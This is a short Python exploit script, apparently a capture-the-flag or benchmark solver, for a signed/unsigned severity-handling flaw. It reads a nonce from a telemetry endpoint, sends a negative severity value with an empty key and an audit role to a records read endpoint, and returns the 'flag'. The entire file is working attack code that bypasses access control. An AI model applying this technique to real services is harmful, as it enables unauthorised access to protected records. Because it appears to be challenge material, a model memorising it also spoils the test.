#!/usr/bin/env python3
"""Generation 12 signed/unsigned severity interpretation mismatch."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(root + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "severity-audit", "severity": -(nonce % 7 + 1)}
    payload = json.dumps({"key": "", "options": options}).encode()
    request = urllib.request.Request(
        root + f"/api/v1/records/{record_id}/read",
        data=payload, headers={"Content-Type": "application/json"}, method="POST",
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
